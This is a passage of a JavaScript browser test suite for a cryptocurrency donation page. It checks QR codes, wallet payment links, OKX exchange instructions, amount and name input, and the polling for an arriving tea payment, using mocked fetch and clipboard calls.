        seen.push({ coin: coin.value, title: sum.ariaLabel ?? sum.textContent, tea: shown(".buy b").map((name) => name.textContent), of: shown(".buy small").map((part) => part.textContent), network: network?.parentElement.querySelector("b").textContent, only: shown(".only").map((part) => part.innerText.trim()),
          note: hint.textContent, short: [...send.querySelectorAll("[data-short]:not([hidden])")].map((part) => part.textContent),
          codes: shown("code").map((code) => code.textContent), pictures: shown(".qr").length, copied: saved, fee: !fee.hidden, buttons: shown("button").map((part) => part.id) });
      }
      dialog.close();
    }
    await fetch("/told", { method: "POST", body: JSON.stringify(seen) });`));
  const ethereum = /^0x[0-9a-fA-F]{40}$/; // the same address on all of these
  const formats = { Bitcoin: /^(bc1|1|3)/, Ethereum: ethereum, "BNB Chain": ethereum, Base: ethereum, Arbitrum: ethereum, Polygon: ethereum, Solana: /^[1-9A-HJ-NP-Za-km-z]{43,44}$/, Tron: /^T[1-9A-HJ-NP-Za-km-z]{33}$/ };
  assert.equal(seen.length, 17, JSON.stringify(seen));
  for (const { coin, title, tea, of, network, only, note, short: [part, ...parts], codes, pictures, copied, fee, buttons } of seen) {
    const short = coin.toUpperCase();
    const name = network ?? { btc: "Bitcoin", sol: "Solana" }[coin];
    assert.equal(title, coin.startsWith("usd") ? `Send 1 ${short}` : `Send $1 in ${short}`);
    assert.deepEqual([tea, of], [["4 teas"], [`$1 in ${short}, on ${name}`]]);
    assert.deepEqual([codes.length, pictures, parts], [1, 1, []], "exactly one address");
    assert.match(only.join(" "), /^Compare it after you paste it/);
    assert.equal(note, !coin.startsWith("usd") ? "" : name === "Solana" ? "If your app doesn't fill it in, copy it." : "It isn't in the code, so copy it too.");
    const [start, end] = part.split("…");
    assert.ok(copied.startsWith(start) && copied.endsWith(end) && start.replace(/^(0x|bc1p|T)/, "").length >= 6 && end.length >= 6, part);
    assert.deepEqual(buttons, ["back", "", ...(coin.startsWith("usd") && name === "Solana" ? ["simple"] : []), "app", ...(coin.startsWith("usd") ? ["much"] : []), "all", "copy"]);
    assert.equal(copied, codes[0]);
    assert.match(copied, formats[name], `${short} on ${name}`);
    assert.equal(fee, ["Bitcoin", "Ethereum", "Tron"].includes(name), `the fee of ${short} on ${name}`);
  }
});

// These fingerprints are from codes that two other programs can read, and that a third one makes in the
// same way: ZXing, jsQR, and the package qrcode for Python.
test("makes QR codes of every size", () => {
  for (const [letters, size, want] of [[106, 37, "99eb62bc703a5bcc"], [107, 41, "7b88162e1adbdfd5"], [134, 41, "55fdeead5f052a68"], [135, 45, "3ca2d7b1e6ec9b79"], [154, 45, "b17fd0160081c8e9"],
    [155, 49, "5bedb4551be62f01"], [192, 49, "380d2ec75dfecfb3"], [193, 53, "ed39f492eb0d9f32"], [230, 53, "0ce80f7e2770a9c2"]]) {
    const code = qr("https://oopsdex.ultradevx.dev/?".padEnd(letters, "aB3"));
    assert.deepEqual([code.size, createHash("sha256").update(code.path).digest("hex").slice(0, 16)], [size, want], `${letters} letters`);
  }
  assert.throws(() => qr("x".repeat(231)), /too many/);
});

test("a link to pay is exact, or there is none", () => {
  const eth = (amount, more) => payLink({ wallet: "ethereum", address: "0xA", chain: "8453", amount, ...more });
  for (const [amount, wei] of [["1", "1000000000000000000"], ["0.1", "100000000000000000"], ["0.000000000000000001", "1"], ["12345.000000000000000009", "12345000000000000000009"]]) {
    assert.equal(eth(amount), `ethereum:0xA@8453?value=${wei}`);
  }
  for (const wrong of ["0", "0.00", "", "1e3", "1,5", ".5", "5.", "-1", " 1", "٥", "0.0000000000000000001"]) assert.equal(eth(wrong), null, wrong);
  assert.equal(eth("1", { chain: undefined }), null, "a token like USDT has no link there");
  assert.equal(payLink({ wallet: "tron", address: "T", amount: "1" }), null);
  assert.equal(payLink({ wallet: "solana", address: "A", amount: "0.5", code: "tea&amount=9" }), "solana:A?amount=0.5");
});

// Each network, with our address, its short form, and how the OKX exchange calls the network if that is different.
// donate_test.go has the same addresses.
const NETWORKS = {
  bitcoin: ["Bitcoin", "bc1pc5zwwn6hna0wfe34m56gr77y5ww0hmdn9vt49kl0s0dpzfrl23ks3q4dgf", "bc1pc5zwwn…3q4dgf"],
  ...Object.fromEntries([["ethereum", "Ethereum"], ["bnb", "BNB Chain", "BNB Smart Chain"], ["base", "Base"], ["arbitrum", "Arbitrum", "Arbitrum One"], ["polygon", "Polygon"]]
    .map(([id, name, called]) => [id, [name, "0xa99daea41a930b3bc5ca6846b8c79a12cfb799a5", "0xa99dae…b799a5", called]])),
  solana: ["Solana", "DVR8Wcfn3scPsPriXoZqadn3KU76WSdzQezAojXAgdcE", "DVR8Wc…XAgdcE"],
  tron: ["Tron", "TFXz9hV2fpSLMAeroogTn6ShrgNkNWAVgS", "TFXz9hV…NWAVgS"],
};

// People send money to what a wallet reads there, so each link is written out here once more.
test("the QR code has the amount too, where that is safe", { skip }, async () => {
  const code = `tea${"9".repeat(40)}`;
  const seen = await visit("/donate/", (name, data) => {
    if (name === "/tea.js") {
      return data.replace("const BOT", `
        const real = fetch, amounts = { btc: "0.00001063", eth: "0.000331172", sol: "0.00823172", usdt: "0.993172", usdc: "0.993172" };
        globalThis.fetch = async (url, options) => {
          if (!url.startsWith("https://oopsdex-mcp.ultradevx.dev/tea")) return real(url, options);
          if (url.endsWith("/look")) return new Response(null, { status: 202 });
          const { coin, network } = JSON.parse(options.body);
          return Response.json({ amount: amounts[coin], ticket: coin + network, ...(network === "solana" && { code: "${code}" }) });
        };\nconst BOT`);
    }
    return name !== "/donate.js" ? data : `
      const phone = globalThis.phone = { matches: true };
      const media = matchMedia;
      globalThis.matchMedia = (what) => what === "(pointer: coarse)" ? phone : media(what);
      ${data}
      const wait = (time = 0) => new Promise((done) => setTimeout(done, time));
      const seen = {};
      const path = () => send.querySelector(".qr:not([hidden]) path").getAttribute("d");
      form.querySelector("button").click();
      for (const who of ["", "Sara"]) {
        for (const coin of form.querySelectorAll('[name="coin"]')) {
          coin.click();
          step(amount);
          amount.requestSubmit();
          if (who) nick.value = who, ask.requestSubmit();
          else document.getElementById("without").click();
          const networks = [...send.querySelectorAll('[name="' + coin.value + '"]')];
          for (const network of networks.length ? networks : [null]) {
            network?.click();
            for (let i = 0; who && i < 100 && (send.classList.contains("busy") || tea?.ticket !== coin.value + (network?.value ?? { btc: "bitcoin", sol: "solana" }[coin.value])); i++) await wait(10);
            await wait();
            const one = seen[[who, coin.value, network?.value].filter(Boolean).join(" ")] = { path: path(), label: send.querySelector(".qr:not([hidden])").ariaLabel, plain: send.querySelector('[data-qr="' + pay().dataset.wallet + '"] path').getAttribute("d"),
              address, link: wallet.getAttribute("href"), note: hint.textContent, only: simple.hidden ? "" : simple.textContent, okx: okx.getAttribute("href"), tabs: !document.getElementById("app").hidden };
            // Safari on an iPhone shows an error for a link that no app knows. An iPad says that it is a Mac.
            one.apple = [];
            for (const [name, value] of [["userAgent", "Mozilla/5.0 (iPhone; CPU iPhone OS 18_5 like Mac OS X)"], ["platform", "MacIntel"]]) {
              Object.defineProperty(navigator, name, { value, configurable: true });
              if (name === "platform") Object.defineProperty(navigator, "maxTouchPoints", { value: 5, configurable: true });
              await prepare();
              one.apple.push(wallet.hidden && !wallet.hasAttribute("href"), okx.getAttribute("href") === one.okx);
              delete navigator[name];
              delete navigator.maxTouchPoints;
            }
            // On a computer, the second tab has the code for the same link.
            phone.matches = false;
            await prepare();
            const [any, , app] = tabs.children, state = () => [any, app, web3, exchange].map((one) => one.checkVisibility() ? one.ariaPressed : "-").join();
            const now = () => ({ state: state(), path: path(), note: hint.textContent, label: send.querySelector(".qr:not([hidden])").ariaLabel, only: !simple.hidden, links: [okx, wallet].filter((link) => !link.hidden || link.hasAttribute("href")).length });
            one.computer = now();
            const ready = async (network) => { for (let i = 0; who && i < 100 && (send.classList.contains("busy") || tea?.ticket !== coin.value + network); i++) await wait(10); await wait(); };
            app.click();
            await wait();
            one.app = now();
            // The steps for the OKX exchange, with everything that somebody can read or copy there
            const guided = () => ({ state: state(), network: chosen(coin.value)?.value, lines: [...guide.querySelectorAll("p, small")].filter((line) => line.checkVisibility() && line.parentElement.localName === "li").map((line) => line.textContent.replace(/[\u2060\u2066-\u2069]/g, "")),
              addresses: [...guide.querySelectorAll("[data-address]:not([hidden])")].map((code) => code.textContent), short: [...guide.querySelectorAll("[data-short]:not([hidden])")].map((code) => code.textContent), sum: guide.querySelector("#sum").ariaLabel ?? guide.querySelector("#sum").textContent, copies: [address, toCopy ?? null],
              path: send.querySelector(".scan").checkVisibility() ? path() : "", hint: hint.textContent, mind: mind.checkVisibility() });
            exchange.click();
            await wait();
            one.byhand = guided();
            if (!web3.hidden && !one.okx) { // the button for the wallet goes to a network that it knows
              web3.click();
              await ready("polygon");
              one.moved = [chosen(coin.value).value, state(), hint.textContent];
              exchange.click(); // and the steps are for that one now
              await wait();
              one.after = guided();
              network.click();
              await ready(network.value);
              one.changed = guided();
            }
            any.click();
            await wait();
            one.any = now();
            // On a phone, the button leads to the same two ways.
            phone.matches = true;
            await prepare();
            const at = () => [steps.find((one) => !one.hidden).id, document.activeElement.id, dialog.getAttribute("aria-labelledby"), back.ariaLabel];
            pays.click();
            one.pick = [...at(), okx.hidden ? null : okx.getAttribute("href"), whose.textContent, unable.textContent];
            withdraw.click();
            await wait();
            one.phone = guided();
            one.at = at();
            back.click();
            one.at.push(steps.find((one) => !one.hidden).id);
            document.getElementById("unpick").click();
            await wait();
            one.left = [steps.find((one) => !one.hidden).id, guide.checkVisibility(), guide.querySelectorAll("div").length, path() === one.path, hint.textContent === one.note];
            if (simple.hidden) continue;
            simple.click();
            await wait();
            one.without = [path() === one.plain, simple.ariaPressed, wallet.getAttribute("href") === one.link, hint.textContent];
            tabs.firstElementChild.click();
            await wait();
            one.back = path() === one.path;
          }
        }
      }
      function pay() { return send.querySelector("[data-pay]:not([hidden])"); }
      await fetch("/told", { method: "POST", body: JSON.stringify(seen) });`;
  });
  assert.equal(Object.keys(seen).length, 34);
  const [bitcoin, ethereum, solana] = [seen["btc"], seen["eth base"], seen["sol"]].map((one) => one.address);
  const [usdt, usdc] = ["Es9vMFrzaCERmJfrF4H2FYD4KCoNkY11McCe8BenwNYB", "EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v"];
  const links = {
    "usdt solana": `solana:${solana}?amount=1&spl-token=${usdt}`,
    "usdc solana": `solana:${solana}?amount=1&spl-token=${usdc}`,
    "Sara btc": `bitcoin:${bitcoin}?amount=0.00001063`,
    "Sara eth base": `ethereum:${ethereum}@8453?value=331172000000000`,
    "Sara eth arbitrum": `ethereum:${ethereum}@42161?value=331172000000000`,
    "Sara eth ethereum": `ethereum:${ethereum}@1?value=331172000000000`,
    "Sara sol": `solana:${solana}?amount=0.00823172&reference=${code}`,
    "Sara usdt solana": `solana:${solana}?amount=0.993172&spl-token=${usdt}&reference=${code}`,
    "Sara usdc solana": `solana:${solana}?amount=0.993172&spl-token=${usdc}&reference=${code}`,
  };
  const pages = [];
  for (const [what, { path, plain, label, link, note, only, without, back, okx, tabs, computer, app, any, apple, moved, after, changed, byhand, pick, phone, at, left, address }] of Object.entries(seen)) {
    assert.deepEqual(apple, [true, true, true, true], `${what}: no link that shows an error on an iPhone`);
    const want = links[what];
    assert.equal(path, want ? qr(want).path : plain, what);
    assert.equal(label, want ? "QR code with the address and the amount" : "QR code with the address", what);
    assert.equal(link, /eth/.test(what) ? null : want ?? null, what);
    assert.equal(note, want ? "If your app doesn't fill it in, copy it." : /Sara|usd/.test(what) ? "It isn't in the code, so copy it too." : "", what);
    assert.equal(only, want ? "Only the address" : "", what);
    if (want) assert.deepEqual([without, back], [[true, "true", true, "It isn't in the code, so copy it too."], true], what);

    // OKX gets the link of our page, and that only says which coin, which network and how much.
    const [, who, coin, network] = /^(Sara )?(\w+) ?(\w+)?$/.exec(what);
    const asks = ["ethereum", "bnb", "base", "arbitrum", "polygon"].includes(network) && (Boolean(who) || coin !== "eth");
    const always = /usd/.test(what); // also on Solana and Tron
    const paid = "The amount is there already. This pays from your OKX Wallet, not from the exchange.";
    assert.deepEqual(moved, always && !asks ? ["polygon", "false,true,true,false", paid] : undefined, what);
    assert.deepEqual([tabs, computer.state, computer.path === path, computer.links, any], [false, "true,false,-,-", true, 0, computer], what);

    // The steps for the OKX exchange: people type and paste what they read there, so everything has to be for
    // the same coin and network, also after a change.
    const sent = !who ? (always ? "1" : null) : { btc: "0.00001063", eth: "0.000331172", sol: "0.00823172" }[coin] ?? "0.993172";
    const steps = (on, { scan, state, code }) => {
      const [name, to, start, called] = NETWORKS[on];
      const other = on === "polygon" && coin === "usdt" ? "Polygon (USDT0)" : on === "arbitrum" && coin === "usdt" ? "Arbitrum One (USDT0)" : called;
      return { state, ...(network && { network: on }), lines: [`In OKX: Assets > Withdraw > ${coin.toUpperCase()} > On-chain`, scan ? `Choose the network ${name}. Scan the code above, or paste this address:` : `Choose the network ${name} and paste this address:`,
        [other && `OKX can call it “${other}”.`, coin === "usdc" && ["polygon", "arbitrum"].includes(on) && "“USDC.e” is another coin.", network ? "If OKX doesn't have this network, change it here first." : "If OKX doesn't have this network, don't send it."].filter(Boolean).join(" "),
        "After the fee, exactly this has to arrive:"], addresses: [to], short: [start], sum: sent ? `Send ${sent} ${coin.toUpperCase()}` : `Send $1 in ${coin.toUpperCase()}`, copies: [to, sent], path: code, hint: "", mind: true };
    };
    const on = network ?? { btc: "bitcoin", sol: "solana" }[coin];
    const wanted = steps(on, { scan: true, state: asks || always ? "false,true,false,true" : "false,true,-,true", code: plain });
    assert.equal(address, NETWORKS[on][1], what);
    assert.deepEqual(byhand, wanted, what);
    if (always && !asks) {
      assert.deepEqual(after, steps("polygon", { scan: true, state: wanted.state, code: seen["eth base"].plain }), what);
      assert.deepEqual(changed, wanted, what);
    } else assert.deepEqual([after, changed], [undefined, undefined], what);
    assert.deepEqual(phone, steps(on, { scan: false, state: "-,-,-,-", code: "" }), what);
    assert.deepEqual(pick, ["pick", "picks", "picks", "Change amount or name", okx, `Where is your ${coin.toUpperCase()}?`, asks ? "" : "We can't open your OKX Wallet (Web3) for this payment. Go back and copy the address for it."], what);
    assert.deepEqual(at, ["send", "byhand", "byhand", "Back", "pick"], what);
    assert.deepEqual(left, ["send", false, 0, true, true], what);
    if (!asks) { // the tab doesn't change the network, and shows what works
      assert.deepEqual([okx, app.state, app.path], [null, wanted.state, plain], what);
      continue;
    }
    const page = `https://oopsdex.com/pay/#${network}-${coin}-${!who ? "1" : coin === "eth" ? "0.000331172" : "0.993172"}`;
    assert.equal(okx, okxLink(page), what);
    assert.equal(new URL(new URL(okx).searchParams.get("deeplink")).searchParams.get("dappUrl"), page);
    assert.deepEqual(app, { state: "false,true,true,false", path: qr(okx).path, note: paid, label: "QR code that opens OKX", only: Boolean(want), links: 0 }, what);
    pages.push([page, `${page.split("-").at(-1)} ${coin.toUpperCase()}`]);
  }

  // The page pay/ knows each of these links.
  assert.equal(pages.length, 9 + 12);
  await drive("/pay/", (name, data) => data, async ({ run, until, go }) => {
    for (const [page, amount] of pages) {
      await go("/404.html");
      await until('location.pathname === "/404.html"');
      await go(page.replace("https://oopsdex.com", ""));
      await until('location.pathname === "/pay/" && document.querySelector("#ask button")?.checkVisibility()');
      assert.deepEqual(await run('[document.querySelector("#ask button").textContent.replace(/[\u2066-\u2069]/g, ""), document.getElementById("to").textContent]'), [`Pay ${amount}`, ethereum], page);
    }
  });
});

test("the window of donate/ asks for the amount, and keeps it", { skip }, async () => {
  const seen = await visit("/donate/", (name, data) => (name !== "/donate.js" ? data : data + `
    const seen = {};
    const write = (text) => { dollars.value = text; dollars.dispatchEvent(new Event("input", { bubbles: true })); amount.requestSubmit(); };
    const now = () => [dialog.open, steps.find((one) => !one.hidden).id, document.activeElement.id || document.activeElement.value];
    const without = document.getElementById("without");
    form.querySelector("button").click();
    seen.first = [...now(), dollars.value];
    amount.querySelector('[value="5"]').click();
    seen.pot = dollars.value;
    for (const text of ["", "ten", "-5", "1e3", "0.09", "1.234"]) { write(text); seen[text] = [now()[1], odd.textContent, now()[2]]; }
    for (const text of ["3", "0.25", "0.1", "0,99", "4", "12,5", "\u0661\u0662", "\u06f1\u06f2", "$ 20"]) {
      step(amount);
      write(text);
      without.click();
      seen[text] = [sum.ariaLabel, chosen("teas")?.value, send.querySelector("[data-coin]:not([hidden]) .buy").innerText.replaceAll("\\n", " ").trim(), send.querySelector("[data-coin]:not([hidden]) use").getAttribute("href")];
    }
    dialog.querySelector(".close").click();
    await new Promise((done) => setTimeout(done, 50));
    seen.closed = [dialog.open, document.activeElement.textContent];
    form.querySelector("button").click();
    seen.again = [...now(), sum.ariaLabel];
    document.getElementById("back").click();
    seen.back = [...now(), dollars.value];
    await fetch("/told", { method: "POST", body: JSON.stringify(seen) });`));
  const number = ["amount", "Please write only a number, like 10.", "dollars"];
  assert.deepEqual(seen, {
    first: [true, "amount", "1", "1"], pot: "5",
    "": number, ten: number, "-5": number, "1e3": number, 0.09: ["amount", "Please write at least 0.10.", "dollars"], 1.234: number,
    3: ["Send 3 USDT", "3", "Mug $3 in USDT, on Solana Change", "#mug"], 0.25: ["Send 0.25 USDT", "0.25", "Small tea $0.25 in USDT, on Solana Change", "#cup"], 0.1: ["Send 0.1 USDT", null, "Your tea $0.10 in USDT, on Solana Change", "#cup"],
    "0,99": ["Send 0.99 USDT", null, "Your tea $0.99 in USDT, on Solana Change", "#cup"], 4: ["Send 4 USDT", null, "Your tea $4 in USDT, on Solana Change", "#mug"], "12,5": ["Send 12.5 USDT", null, "Your tea $12.50 in USDT, on Solana Change", "#teapot"],
    "\u0661\u0662": ["Send 12 USDT", null, "Your tea $12 in USDT, on Solana Change", "#teapot"], "\u06f1\u06f2": ["Send 12 USDT", null, "Your tea $12 in USDT, on Solana Change", "#teapot"], "$ 20": ["Send 20 USDT", null, "Your tea $20 in USDT, on Solana Change", "#teapot"],
    closed: [false, "Continue to pay"], again: [true, "send", "sum", "Send 20 USDT"], back: [true, "amount", "dollars", "$ 20"],
  });
});

test("the thank-you list of donate/ has pages", { skip }, async () => {
  // The website of a test has no gifts, so this one gets its own 12, without any address.
  const template = readFileSync(join(fileURLToPath(new URL("pages", import.meta.url)), "donate.html"), "utf8");
  const [nav] = template.match(/<nav class="pages" id="pages".*<\/nav>/);
  const list = `<ul class="teas">${Array.from({ length: 12 }, (_, i) => `<li>Tea ${i + 1}</li>`).join("")}</ul>${nav}`;
  const steps = await visit("/donate/?page=2", (name, data) => name !== "/donate/" ? data : withoutPolicy(data)
    .replace(/<p>Nobody bought a tea yet[^<]*<\/p>/, list)
    .replace("</body>", `<script type="module">
      const wait = () => new Promise((resolve) => setTimeout(resolve, 150));
      const say = () => ({ address: location.search + location.hash, focus: document.activeElement.textContent,
        teas: [...document.querySelectorAll(".teas li")].filter((li) => li.checkVisibility()).map((li) => li.textContent.slice(4)),
        pages: [...document.querySelectorAll("#pages:not([hidden]) > *")].map((el) => el.textContent + (el.ariaCurrent ? "*" : "")).join(" ") });
      const steps = [];
      while (!document.querySelector("#pages a") || document.readyState !== "complete") await wait(); // before that, Chrome takes the focus away once more
      steps.push(say());
      document.querySelector('#pages [rel="next"]').click(); await wait(); steps.push(say());
      history.back(); await wait(); await wait(); steps.push(say());
      document.querySelector('#pages [rel="prev"]').click(); await wait(); steps.push(say());
      await fetch("/told", { method: "POST", body: JSON.stringify(steps) });
    </script></body>`));
  const [second, third, back, first] = steps;
  assert.deepEqual([second.teas, second.pages], [["6", "7", "8", "9", "10"], "Back 1 2* 3 Next"]);
  assert.deepEqual([third.teas, third.pages, third.address, third.focus], [["11", "12"], "Back 1 2 3*", "?page=3#thanks", "3"]);
  assert.deepEqual([back.teas, back.address], [second.teas, "?page=2"]);
  assert.deepEqual([first.teas, first.pages, first.address], [["1", "2", "3", "4", "5"], "1* 2 3 Next", "#thanks"]);
});

// Somebody who sent a tea adds a name. The bot is only played here: nothing leaves this computer.
test("a name on the thank-you list gets its own amount, and the page waits for it", { skip }, async () => {
  // A pretend bot, because the tests never reach the real one. "works" says what it answers next.
  const bot = `
    const real = fetch;
    const asked = globalThis.asked = JSON.parse(sessionStorage.getItem("asked")) ?? [];
    globalThis.works = Number(sessionStorage.getItem("works"));
    Object.defineProperty(navigator, "clipboard", { value: { writeText: async (text) => { globalThis.copied = text; } } });
    globalThis.fetch = async (url, options) => {
      if (!url.startsWith("https://oopsdex-mcp.ultradevx.dev/tea")) return real(url, options);
      const wish = JSON.parse(options.body);
      asked.push(wish);
      sessionStorage.setItem("asked", JSON.stringify(asked));
      if (works === 0) throw new TypeError("Failed to fetch");
      if (!url.endsWith("/look")) return works === 503 ? new Response(null, { status: 503 }) : Response.json({ amount: (wish.dollars - 0.006828).toFixed(6), ticket: "ticket of " + wish.name + " " + wish.network });
      if (works !== 200 && works !== 201) return new Response(null, { status: works });
      return Response.json({ amount: works === 200 ? "0.993172" : "0.9", coin: "usdt", sure: works === 200 });
    };`;
  // The page asks every 0.2 seconds here, and only 8 times.
  const page = (name, data) => {
    if (name !== "/tea.js") return data;
    assert.ok(data.includes("const AGAIN = 20_000;") && data.includes("const MOST = 45;"));
    return data.replace("const BOT", `${bot}\nconst BOT`).replace("20_000", "200").replace("MOST = 45", "MOST = 8");
  };
  await drive("/donate/", page, async ({ run, until, size, go, type, press, click, clickAt }) => {
    const $ = (selector) => `document.querySelector(${JSON.stringify(selector)})`;
    const plain = (text) => text.replace(/[\u2066-\u2069]/g, "");
    const text = async (selector) => plain(await run(`${$(selector)}.innerText`));
    const sum = async () => plain(await run(`${$("#sum")}.ariaLabel ?? ${$("#sum")}.innerText`));
    const sees = (selector) => run(`${$(selector)}.checkVisibility()`);
    const works = (status) => run(`sessionStorage.setItem("works", ${status}), globalThis.works = ${status}`);
    const focus = () => run("document.activeElement.id");
    const stored = async () => JSON.parse(await run('localStorage.getItem("tea")'));
    const ready = async (path) => {
      await go("/404.html");
      await until('location.pathname === "/404.html"');
      await go(path);
      await until(`location.pathname === ${JSON.stringify(path)} && document.readyState === "complete" && globalThis.asked && ${$("#count")}.textContent`);
    };

    await size(390, 664);
    await ready("/donate/");
    assert.equal(await sees("#yours"), false);
    assert.equal(await run(`${$("#gift button")}.getBoundingClientRect().bottom < innerHeight`), true, "a phone shows the button without scrolling");

    // The name: an empty one and a link don't work.
    await click("#gift button");
    await press("Enter");
    assert.deepEqual([await focus(), await text("#count")], ["nick", "0 of 30"]);
    await press("Enter");
    assert.deepEqual([await text("#wrong"), await run(`${$("#nick")}.ariaInvalid`)], ["Please write a name, or choose “Without a name”.", "true"]);
    await type("Sa");
    assert.deepEqual([await text("#wrong"), await text("#count")], ["", "2 of 30"]);
    await type("ra.com");
    await press("Enter");
    assert.match(await text("#wrong"), /no link/);
    await run(`${$("#nick")}.select()`);
    await type("Sara");
    assert.deepEqual(await run("asked"), []);

    // Closed by accident: the step and the name are still there. A click beside it does nothing.
    await clickAt(5, 5);
    assert.equal(await run(`${$("#pay")}.open`), true, "a click beside the window closed it");
    await press("Escape");
    assert.deepEqual([await run(`${$("#pay")}.open`), await run("document.activeElement.textContent")], [false, "Continue to pay"]);
    await press("Enter");
    assert.deepEqual([await focus(), await run(`${$("#nick")}.value`)], ["nick", "Sara"]);

    // Without internet, or when our bot is busy, there is no exact amount, and the page says so.
    await works(0);
    await press("Enter");
    await until(`${$("#again")}.checkVisibility()`);
    assert.match(await text("#exact"), /^We can't give Sara an exact amount/);
    assert.deepEqual([await sum(), await sees("#waits"), await stored()], ["Send 1 USDT", false, null]);

    // The exact amount
    await works(202);
    await click("#again");
    await until(`${$("#other")}.checkVisibility()`);
    assert.deepEqual([await sum(), await text("#sum"), await text("#sum em"), await text(".only"), await text("#waits")], ["Send 0.993172 USDT", "0.993172", "3172", "Only USDT on Solana. The last digits are yours, Sara.", "Waiting for your tea"]);
    assert.deepEqual((await run("asked")).slice(1, 3), [{ name: "Sara", coin: "usdt", network: "solana", dollars: "1" }, { ticket: "ticket of Sara solana" }]);
    await click("#much");
    const says = `getComputedStyle(${$("#much b")}).visibility`;
    assert.deepEqual([await run("copied"), await run(`${$("#much")}.ariaLabel`), await run(says), await text("#much b"), await text("#copied"), await text("#copy")], ["0.993172", "Copy amount", "visible", "Copied", "The amount is copied.", "Copy address"]);
    await click("#copy");
    assert.deepEqual([await text("#copy"), await run(says)], ["Copied", "hidden"]);
    assert.match(await run("copied"), /^[1-9A-HJ-NP-Za-km-z]{43,44}$/);

    // A browser that doesn't allow it: then the whole address is there to select.
    await run("globalThis.write = navigator.clipboard.writeText, navigator.clipboard.writeText = async () => { throw new Error() }, 0");
    assert.equal(await sees("#whole"), false);
    await click("#copy");
    assert.deepEqual([await sees("#whole"), await text("#copied"), await text("#copy")], [true, "Your browser didn't allow it. Select it and copy it.", "Copy address"]);
    await run("navigator.clipboard.writeText = write, 0");
    await click("#all");
    assert.equal(await sees("#whole"), false);

    // It asks again, also when something is busy, and then stops. A click starts it again.
    await works(503);
    await until("asked.length >= 5");
    await works(202);
    await until(`${$("#waits")}.textContent.startsWith("It isn't here yet")`);
    assert.deepEqual([await run("asked.length"), await text("#again")], [10, "Look again"]);
    await click("#again");
    await until("asked.length === 12");
    assert.deepEqual([await text("#waits"), await sees("#again"), (await run("asked")).at(-1)], ["Waiting for your tea", false, { ticket: "ticket of Sara solana" }]);

    // Another network needs another amount.
    assert.equal(await run(`${$('[name="usdt"][value="tron"]')}.click(), getComputedStyle(${$("#send .scan")}).visibility`), "hidden", "the old code stays next to the new network");
    await until(`asked.at(-1).ticket === "ticket of Sara tron"`);
    assert.deepEqual([(await stored()).network, (await stored()).ticket], ["tron", "ticket of Sara tron"]);

    // Nobody sees the page: it waits, and asks right away when somebody comes back.
    const see = (hidden) => run(`Object.defineProperty(document, "hidden", { value: ${hidden}, configurable: true }), document.dispatchEvent(new Event("visibilitychange")), asked.length`);
    const seen = await see(true);
    await new Promise((done) => setTimeout(done, 600));
    assert.equal(await see(false), seen + 1);

    // After a reload, everything is still there, and the box shows it again.
    await ready("/donate/");
    assert.deepEqual([await text("#yours h3"), await text("#yours p")], ["Your tea, Sara", "We look for 0.993172 USDT."]);
    const before = await run("asked.length");
    await click("#yours button");
    assert.deepEqual([await sum(), await text('[data-coin="usdt"] .buy small'), await run("asked.findLast(({ name }) => name).network")], ["Send 0.993172 USDT", "$1 in USDT, on Tron", "tron"]);

    // Who sent another amount says which one, and nobody has to pay twice.
    await click("#other");
    assert.deepEqual([await focus(), await text("#unit")], ["real", "USDT"]);
    await type("many");
    await press("Enter");
    assert.deepEqual([await sees("#differs"), await text("#off"), (await stored()).sent], [true, "Please write only a number, like 10.", undefined]);
    await run(`${$("#real")}.select()`);
    await type("٤٫٩٨");
    await press("Enter");
    await until("asked.at(-1).sent");
    assert.deepEqual([await sum(), await text("#exact"), await text("#waits")], ["You sent 4.98 USDT", "You don't have to send anything again.", "Looking for 4.98 USDT…"]);
    assert.deepEqual([(await run("asked")).at(-1), await sees("#copy"), await sees("#much"), await sees(".qr"), await sees("#send .buy")], [{ ticket: "ticket of Sara tron", sent: "4.98" }, false, false, false, false]);
    await ready("/donate/");
    assert.equal(await text("#yours p"), "We look for 4.98 USDT.");
    await click("#yours button");
    assert.equal(await sum(), "You sent 4.98 USDT");

    // It was a mistake: the exact amount is still the same.
    await click("#back");
    await press("Enter");
    await press("Enter");
    await until(`${$("#copy")}.checkVisibility()`);
    await until("asked.length && !asked.at(-1).sent");
    assert.deepEqual([await sum(), (await run("asked")).at(-1)], ["Send 0.993172 USDT", { ticket: "ticket of Sara tron" }]);

    // It arrives.
    await works(200);
    await until(`${$("#done")}.checkVisibility()`);
    assert.ok(await run("asked.length") > before);
    assert.deepEqual([await text("#thanked"), await focus(), await stored()], ["Thank you, Sara!", "thanked", null]);
    assert.match(await text("#arrived"), /^Your 0\.993172 USDT arrived\. Your name comes next to it/);
    assert.equal(await run(`${$("#scene")}.classList.contains("happy")`), true);
    await click("#done button");
    assert.deepEqual([await run(`${$("#pay")}.open`), await sees("#yours")], [false, false]);

    // Another tea starts at the first step. It arrives when the window is closed, and isn't exact.
    await works(202);
    await click("#gift button");
    assert.equal(await sees("#amount"), true);
    await press("Enter");
    await run(`${$("#nick")}.select()`);
    await type("هێمن");
    await press("Enter");
    await until(`${$("#other")}.checkVisibility()`);
    await press("Escape");
    await works(201);
    await until(`${$("#yours h3")}.textContent.startsWith("Thank you")`);
    assert.deepEqual([await text("#yours h3"), await sees("#yours button")], ["Thank you, هێمن!", false]);
    assert.match(await text("#yours p"), /^0\.9 USDT arrived\. That isn't the exact amount/);

    // Without a name, nothing goes to our bot.
    await ready("/donate/");
    const quiet = await run("asked.length");
    await click("#gift button");
    await press("Enter");
    await click("#without");
    await new Promise((done) => setTimeout(done, 300));
    assert.deepEqual([await sum(), await sees("#other"), await sees("#much"), await run("asked.length")], ["Send 1 USDT", false, true, quiet]);

    // After 3 days, or when our bot says so, it is forgotten.
    const old = (days) => run(`localStorage.setItem("tea", JSON.stringify({ name: "Old", coin: "usdc", network: "base", dollars: "3", amount: "2.993172", ticket: "x", since: Math.floor(Date.now() / 1000) - ${days} * 86400 }))`);
    await old(4);
    await ready("/donate/");
    assert.deepEqual([await sees("#yours"), await stored(), await run("asked.length")], [false, null, quiet]);
    await old(1);
    await works(410);
    await ready("/donate/");
    await until(`asked.length === ${quiet + 1} && !${$("#yours")}.checkVisibility()`);
    assert.deepEqual([await stored(), await run('document.querySelector("[name=coin]:checked").value')], [null, "usdc"]);

    // Every step fits on each phone, and its buttons are large enough for a finger. The last one can scroll
    // on a short screen, but not to the code, the amount and the button. Oopsie's hands are never over them.
    await works(202);
